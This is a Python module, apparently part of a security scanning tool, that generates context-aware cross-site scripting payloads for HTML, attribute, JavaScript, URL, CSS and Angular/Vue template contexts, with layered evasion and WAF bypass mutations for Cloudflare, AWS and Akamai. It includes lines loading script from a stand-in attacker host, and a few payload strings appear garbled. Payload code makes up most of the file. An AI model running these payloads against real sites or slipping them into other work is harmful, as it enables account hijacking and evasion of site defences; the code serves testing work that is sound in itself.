"""
XSS Grammar Engine - Standard Implementation

Context-aware XSS payload generation using grammar rules.
Generates payloads appropriate for the injection context.

Contexts:
1. HTML Body: <script>, <img>, <svg> tags
2. Attribute Value: Event handlers, javascript: URLs
3. JavaScript String: Breaking out of strings
4. URL Parameter: javascript: and data: URLs
5. Style Context: CSS expressions, url()
6. Template Context: Angular, React, Vue expressions

Author: V-8 Security Research Team
Classification: ADVANCED PAYLOAD GENERATION
"""

import random
import re
import urllib.parse
from dataclasses import dataclass
from enum import Enum
from typing import Callable, Dict, List, Optional, Set


class XSSContext(Enum):
    """Injection context types."""
    HTML_BODY = "html_body"
    ATTRIBUTE_UNQUOTED = "attribute_unquoted"
    ATTRIBUTE_SINGLE = "attribute_single"
    ATTRIBUTE_DOUBLE = "attribute_double"
    JAVASCRIPT_STRING = "javascript_string"
    JAVASCRIPT_TEMPLATE = "javascript_template"
    URL_PARAMETER = "url_parameter"
    STYLE = "style"
    TEMPLATE_ANGULAR = "template_angular"
    TEMPLATE_VUE = "template_vue"
    GENERIC = "generic"


class XSSType(Enum):
    """XSS vulnerability types."""
    REFLECTED = "reflected"
    STORED = "stored"
    DOM = "dom"


@dataclass
class XSSPayload:
    """Generated XSS payload with metadata."""
    value: str
    context: XSSContext
    xss_type: XSSType
    evasion_level: int
    description: str
    
    @property
    def canary(self) -> str:
        """Extract canary from payload for detection."""
        # Extract alphanumeric identifier
        match = re.search(r"[a-zA-Z0-9]{6,}", self.value)
        return match.group() if match else ""


class XSSGrammarEngine:
    """
    Context-Aware XSS Payload Generator.
    
    Generates payloads tailored to the injection context,
    ensuring higher success rates and fewer false positives.
    
    Usage:
        engine = XSSGrammarEngine()
        
        # Generate generic payloads
        payloads = engine.generate(count=50)
        
        # Generate context-specific payloads
        payloads = engine.generate(
            count=50,
            context=XSSContext.JAVASCRIPT_STRING,
            evasion_level=3
        )
        
        # Detect context from response
        context = engine.detect_context(response_text, injection_point)
        payloads = engine.generate(count=20, context=context)
    """
    
    # ==========================================================================
    # ELEMENT DEFINITIONS
    # ==========================================================================
    
    # HTML tags that can execute JavaScript
    EXECUTABLE_TAGS = [
        "script", "img", "svg", "body", "iframe", "input",
        "button", "a", "video", "audio", "source", "object",
        "embed", "marquee", "details", "math", "isindex",
    ]
    
    # Event handlers
    EVENT_HANDLERS = [
        "onerror", "onload", "onclick", "onfocus", "onmouseover",
        "onmouseenter", "oninput", "onchange", "onblur", "ondblclick",
        "onkeydown", "onkeyup", "onkeypress", "onsubmit", "onreset",
        "onresize", "onscroll", "ontouchstart", "ontouchmove",
        "onpointerover", "onanimationend", "ontransitionend",
        "onbeforeinput", "onauxclick", "onfocusin", "onpaste",
    ]
    
    # JavaScript execution functions
    JS_FUNCTIONS = [
        "alert", "confirm", "prompt", "console.log", "eval",
        "setTimeout", "setInterval", "Function",
    ]
    
    # Characters for breaking out of contexts
    BREAK_CHARS = {
        XSSContext.ATTRIBUTE_SINGLE: ["'", "\\'", "&#39;", "&#x27;"],
        XSSContext.ATTRIBUTE_DOUBLE: ['"', '\\"', "&#34;", "&#x22;"],
        XSSContext.JAVASCRIPT_STRING: ["'", '"', "\\x27", "\\x22", "\\u0027"],
        XSSContext.JAVASCRIPT_TEMPLATE: ["`", "${", "}"],
    }
    
    # Protocol handlers
    PROTOCOLS = ["javascript:", "data:text/html,", "data:text/javascript,"]
    
    # Encoding functions
    ENCODINGS = {
        "html_entity": lambda s: "".join(f"&#{ord(c)};" for c in s),
        "html_hex": lambda s: "".join(f"&#x{ord(c):x};" for c in s),
        "url": lambda s: urllib.parse.quote(s),
        "double_url": lambda s: urllib.parse.quote(urllib.parse.quote(s)),
        "unicode": lambda s: "".join(f"\\u{ord(c):04x}" for c in s),
    }
    
    def __init__(self):
        """Initialize XSS grammar engine."""
        self._payload_cache: Set[str] = set()
        self._canary_counter = 0
    
    # ==========================================================================
    # GENERATION METHODS
    # ==========================================================================
    
    def generate(
        self,
        count: int = 50,
        context: XSSContext = XSSContext.GENERIC,
        xss_type: XSSType = XSSType.REFLECTED,
        evasion_level: int = 0,
        unique: bool = True,
    ) -> List[XSSPayload]:
        """
        Generate XSS payloads.
        
        Args:
            count: Number of payloads
            context: Injection context
            xss_type: Type of XSS
            evasion_level: Evasion level 0-5
            unique: Ensure unique payloads
            
        Returns:
            List of XSSPayload objects
        """
        payloads: List[XSSPayload] = []
        attempts = 0
        max_attempts = count * 10
        
        while len(payloads) < count and attempts < max_attempts:
            attempts += 1
            
            # Generate based on context
            payload_str = self._generate_for_context(context)
            
            # Apply evasion
            if evasion_level > 0:
                payload_str = self._apply_evasion(payload_str, evasion_level)
            
            # Add canary
            payload_str = self._add_canary(payload_str)
            
            # Check uniqueness
            if unique and payload_str in self._payload_cache:
                continue
            
            self._payload_cache.add(payload_str)
            
            payloads.append(XSSPayload(
                value=payload_str,
                context=context,
                xss_type=xss_type,
                evasion_level=evasion_level,
                description=f"{context.value} XSS payload",
            ))
        
        return payloads
    
    def generate_strings(self, count: int = 50, **kwargs) -> List[str]:
        """Generate payload strings only."""
        payloads = self.generate(count, **kwargs)
        return [p.value for p in payloads]
    
    def detect_context(self, html: str, canary: str) -> XSSContext:
        """
        Detect injection context from HTML response.
        
        Args:
            html: HTML response body
            canary: Canary value to locate
            
        Returns:
            Detected XSSContext
        """
        if canary not in html:
            return XSSContext.GENERIC
        
        # Find canary position
        pos = html.find(canary)
        
        # Get surrounding context
        before = html[max(0, pos - 100):pos]
        after = html[pos + len(canary):pos + len(canary) + 50]
        
        # Check for JavaScript context
        if re.search(r"<script[^>]*>", before, re.IGNORECASE):
            if "'" in before and "'" not in after[:10]:
                return XSSContext.JAVASCRIPT_STRING
            if '"' in before and '"' not in after[:10]:
                return XSSContext.JAVASCRIPT_STRING
            if "`" in before:
                return XSSContext.JAVASCRIPT_TEMPLATE
        
        # Check for attribute context
        attr_match = re.search(r'(\w+)\s*=\s*["\']?[^"\']*$', before)
        if attr_match:
            if before.endswith("'"):
                return XSSContext.ATTRIBUTE_SINGLE
            elif before.endswith('"'):
                return XSSContext.ATTRIBUTE_DOUBLE
            else:
                return XSSContext.ATTRIBUTE_UNQUOTED
        
        # Check for style context
        if re.search(r"<style[^>]*>", before, re.IGNORECASE):
            return XSSContext.STYLE
        
        # Check for template contexts
        if "{{" in before or "}}" in after:
            if "ng-" in html or "angular" in html.lower():
                return XSSContext.TEMPLATE_ANGULAR
            elif "v-" in html or "vue" in html.lower():
                return XSSContext.TEMPLATE_VUE
        
        # Default to HTML body
        return XSSContext.HTML_BODY
    
    def _generate_for_context(self, context: XSSContext) -> str:
        """Generate payload for specific context."""
        if context == XSSContext.HTML_BODY:
            return self._gen_html_body()
        elif context in (XSSContext.ATTRIBUTE_SINGLE, XSSContext.ATTRIBUTE_DOUBLE, XSSContext.ATTRIBUTE_UNQUOTED):
            return self._gen_attribute(context)
        elif context == XSSContext.JAVASCRIPT_STRING:
            return self._gen_js_string()
        elif context == XSSContext.JAVASCRIPT_TEMPLATE:
            return self._gen_js_template()
        elif context == XSSContext.URL_PARAMETER:
            return self._gen_url()
        elif context == XSSContext.STYLE:
            return self._gen_style()
        elif context == XSSContext.TEMPLATE_ANGULAR:
            return self._gen_angular()
        elif context == XSSContext.TEMPLATE_VUE:
            return self._gen_vue()
        else:
            return self._gen_generic()
    
    def _gen_html_body(self) -> str:
        """Generate HTML body injection payload."""
        tag = random.choice(self.EXECUTABLE_TAGS)
        event = random.choice(self.EVENT_HANDLERS)
        func = random.choice(self.JS_FUNCTIONS)
        
        patterns = [
            f"<{tag} {event}={func}(1)>",
            f"<{tag} {event}=\"{func}(1)\">",
            f"<{tag} src=x {event}={func}(1)>",
            f"<script>{func}(1)</script>",
            f"<script src=//attacker.com/x.js></script>",
            f"<svg onload={func}(1)>",
            f"<img src=x onerror={func}(1)>",
            f"<body onload={func}(1)>",
            f"<input onfocus={func}(1) autofocus>",
            f"<details open ontoggle={func}(1)>",
            f"<marquee onstart={func}(1)>",
            f"<video><source onerror={func}(1)>",
            f"<audio src=x onerror={func}(1)>",
        ]
        
        return random.choice(patterns)
    
    def _gen_attribute(self, context: XSSContext) -> str:
        """Generate attribute breakout payload."""
        event = random.choice(self.EVENT_HANDLERS)
        func = random.choice(self.JS_FUNCTIONS)
        
        if context == XSSContext.ATTRIBUTE_SINGLE:
            return f"' {event}='{func}(1)"
        elif context == XSSContext.ATTRIBUTE_DOUBLE:
            return f'" {event}="{func}(1)"'
        else:
            return f" {event}={func}(1)"
    
    def _gen_js_string(self) -> str:
        """Generate JavaScript string breakout payload."""
        func = random.choice(self.JS_FUNCTIONS)
        
        patterns = [
            f"';{func}(1);//",
            f'";{func}(1);//',
            f"</script><script>{func}(1)</script>",
            f"\\';{func}(1);//",
            f"'+{func}(1)+'",
            f"\"+{func}(1)+\"",
        ]
        
        return random.choice(patterns)
    
    def _gen_js_template(self) -> str:
        """Generate JavaScript template literal breakout."""
        func = random.choice(self.JS_FUNCTIONS)
        
        patterns = [
            f"${{{func}(1)}}",
            f"`+{func}(1)+`",
            f"`;{func}(1)//",
        ]
        
        return random.choice(patterns)
    
    def _gen_url(self) -> str:
        """Generate URL-based XSS payload."""
        func = random.choice(self.JS_FUNCTIONS)
        
        patterns = [
            f"javascript:{func}(1)",
            f"javascript:/**//{func}(1)",
            f"data:text/html,<script>{func}(1)</script>",
            f"java%0ascript:{func}(1)",
            f"&#106;avascript:{func}(1)",
        ]
        
        return random.choice(patterns)
    
    def _gen_style(self) -> str:
        """Generate CSS-based XSS payload."""
        patterns = [
            "</style><script>alert(1)</script>",
            "expression(alert(1))",  # Old IE
            "url(javascript:alert(1))",
            "-moz-binding:url(http://attacker/xss.xml#xss)",
        ]
        
        return random.choice(patterns)
    
    def _gen_angular(self) -> str:
        """Generate Angular template injection payload."""
        patterns = [
            "{{constructor.constructor('alert(1)')()}}",
            "{{$on.constructor('alert(1)')()}}",
            "{{$eval.constructor('alert(1)')()}}",
            "{{a]constructor.prototype.a]constructor.constructor('alert(1)')()}}",
        ]
        
        return random.choice(patterns)
    
    def _gen_vue(self) -> str:
        """Generate Vue template injection payload."""
        patterns = [
            "{{_c.constructor('alert(1)')()}}",
            "{{_v.constructor('alert(1)')()}}",
            "{{this.constructor.constructor('alert(1)')()}}",
        ]
        
        return random.choice(patterns)
    
    def _gen_generic(self) -> str:
        """Generate generic XSS payload."""
        # Mix of all contexts
        generators = [
            self._gen_html_body,
            lambda: self._gen_attribute(XSSContext.ATTRIBUTE_DOUBLE),
            self._gen_js_string,
            self._gen_url,
        ]
        
        return random.choice(generators)()
    
    # ==========================================================================
    # EVASION METHODS
    # ==========================================================================
    
    def _apply_evasion(self, payload: str, level: int) -> str:
        """Apply evasion techniques."""
        if level >= 1:
            payload = self._evasion_case(payload)
        if level >= 2:
            payload = self._evasion_whitespace(payload)
        if level >= 3:
            payload = self._evasion_encoding(payload)
        if level >= 4:
            payload = self._evasion_obfuscation(payload)
        if level >= 5:
            payload = self._evasion_advanced(payload)
        return payload
    
    def _evasion_case(self, payload: str) -> str:
        """Random case variation."""
        tags = ["script", "img", "svg", "body", "iframe", "input"]
        for tag in tags:
            if tag in payload.lower():
                varied = "".join(
                    c.upper() if random.random() > 0.5 else c.lower()
                    for c in tag
                )
                payload = re.sub(tag, varied, payload, flags=re.IGNORECASE)
        return payload
    
    def _evasion_whitespace(self, payload: str) -> str:
        """Inject whitespace variations."""
        variations = ["\t", "\n", "\r", "/", "//"]
        
        # Add whitespace between tag and attribute
        payload = re.sub(r"(<\w+)\s+", r"\1" + random.choice(variations), payload)
        return payload
    
    def _evasion_encoding(self, payload: str) -> str:
        """Apply encoding to parts of payload."""
        # HTML entity encode some characters
        if random.random() > 0.5:
            payload = payload.replace("<", "&#60;")
        if random.random() > 0.5:
            payload = payload.replace(">", "&#62;")
        return payload
    
    def _evasion_obfuscation(self, payload: str) -> str:
        """Obfuscate JavaScript."""
        # String.fromCharCode obfuscation
        if "alert" in payload:
            obf = "String.fromCharCode(97,108,101,114,116)"
            payload = payload.replace("alert", f"eval({obf})")
        return payload
    
    def _evasion_advanced(self, payload: str) -> str:
        """Standard evasion techniques."""
        # SVG namespace tricks
        if "<svg" in payload.lower():
            payload = payload.replace("<svg", "<svg xmlns='http://www.w3.org/2000/svg'")
        
        # Unicode normalization bypass
        if "script" in payload.lower():
            payload = payload.replace("script", "scr\u0130pt")  # Turkish I
        
        return payload
    
    def _add_canary(self, payload: str) -> str:
        """Add unique canary for detection."""
        self._canary_counter += 1
        canary = f"V8XSS{self._canary_counter:06d}"
        
        # Add canary where appropriate
        if "alert(1)" in payload:
            return payload.replace("alert(1)", f"alert('{canary}')")
        elif ">" in payload and not payload.endswith(">"):
            return payload.replace(">", f">{canary}", 1)
        else:
            return payload + canary
    
    # ==========================================================================
    # MUTATION METHODS
    # ==========================================================================
    
    def mutate(
        self,
        payload: str,
        waf_type: Optional[str] = None,
        count: int = 10
    ) -> List[str]:
        """
        Generate mutations of existing payload.
        
        Args:
            payload: Original payload
            waf_type: WAF type for specific bypasses
            count: Number of mutations
            
        Returns:
            List of mutated payloads
        """
        mutations: Set[str] = {payload}
        
        # Apply evasion levels
        for level in range(1, 6):
            mutated = self._apply_evasion(payload, level)
            mutations.add(mutated)
        
        # WAF-specific mutations
        if waf_type:
            waf_mutations = self._waf_bypass(payload, waf_type)
            mutations.update(waf_mutations)
        
        # Fill to count
        while len(mutations) < count:
            level = random.randint(1, 5)
            mutated = self._apply_evasion(payload, level)
            mutations.add(mutated)
        
        return list(mutations)[:count]
    
    def _waf_bypass(self, payload: str, waf_type: str) -> List[str]:
        """WAF-specific bypass techniques."""
        waf_type = waf_type.lower()
        mutations = []
        
        if "cloudflare" in waf_type:
            mutations.append(payload.replace("<script>", "<scr<script>ipt>"))
            mutations.append(payload.replace("onerror", "onerror\t"))
        elif "aws" in waf_type:
            mutations.append(payload.replace("<", "\x00<"))
            mutations.append(payload.replace("javascript:", "java\tscript:"))
        elif "akamai" in waf_type:
            mutations.append(payload.replace("alert", "a]e]r]t".replace("]", "\\")))
        
        return mutations
    
    def clear_cache(self):
        """Clear payload cache."""
        self._payload_cache.clear()
        self._canary_counter = 0


# Singleton instance
_xss_grammar_engine: Optional[XSSGrammarEngine] = None


def get_xss_grammar_engine() -> XSSGrammarEngine:
    """Get or create XSS grammar engine singleton."""
    global _xss_grammar_engine
    if _xss_grammar_engine is None:
        _xss_grammar_engine = XSSGrammarEngine()
    return _xss_grammar_engine


__all__ = [
    "XSSGrammarEngine",
    "get_xss_grammar_engine",
    "XSSPayload",
    "XSSContext",
    "XSSType",
]
